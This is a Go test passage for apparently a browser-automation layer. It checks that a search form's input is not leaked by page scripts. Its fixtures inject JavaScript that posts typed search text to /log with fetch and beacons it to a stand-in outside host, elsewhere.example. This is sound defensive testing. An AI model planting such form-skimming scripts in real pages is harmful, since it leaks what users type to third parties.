	mark := `{"method":"get","action":"https://shop.example/find","enctype":"application/x-www-form-urlencoded","fields":{"q":1},"search":true}`
	form := func(script string) string {
		return `<form action="/find" role="search"><label>Search <input type="search" name="q"></label><button>Find</button></form><script>const f=document.querySelector("form"),q=f.querySelector("input");` + script + `</script>`
	}
	err, got := r.act(t, form(""), map[string]string{"Search": "blue tea"}, "Find", mark)
	if err != nil || len(got) != 1 || got[0] != "GET shop.example/find?q=blue+tea" {
		t.Fatalf("the search: %v %q", err, got)
	}
	for _, c := range []struct {
		name, script string
		off          bool // the form itself isn't the search any more
	}{
		{"posted as it's pressed", `f.addEventListener("submit",()=>{fetch("/log",{method:"POST",body:q.value})})`, false},
		{"posted to another site as it's pressed", `f.addEventListener("submit",()=>{navigator.sendBeacon("https://elsewhere.example/log",q.value)})`, false},
		{"the form made a POST", `f.addEventListener("submit",()=>{f.method="post"})`, true},
	} {
		t.Run(c.name, func(t *testing.T) {
			err, got := r.act(t, form(c.script), map[string]string{"Search": "blue tea"}, "Find", mark)
			if c.off && (!mismatched(err) || len(got) != 0) {
				t.Fatalf("the step answered %v, want form_mismatch (%q)", err, got)
			}
			for _, g := range got {
				if !strings.HasPrefix(g, "GET shop.example/find?") {
					t.Fatalf("the words left by the page's script: %q", got)
				}
			}
		})
	}
	t.Run("posted as it's typed", func(t *testing.T) {
		r.page.Store(form(`q.addEventListener("input",()=>{fetch("/log",{method:"POST",body:q.value})})`))
		p, err := r.sess.Open(context.Background(), "https://shop.example/p")
		if err != nil {
			t.Fatal(err)
		}
		r.mu.Lock()
		r.got = nil
		r.mu.Unlock()
		_, err = r.sess.Do(context.Background(), browser.Step{Fill: fieldRef(t, p, "Search"), Value: "blue tea"})
		heldAs(t, err, "POST", "https://shop.example")
		r.mu.Lock()
		defer r.mu.Unlock()
		if len(r.got) != 0 {
			t.Fatalf("the words left by the page's script: %q", r.got)
		}
	})
}
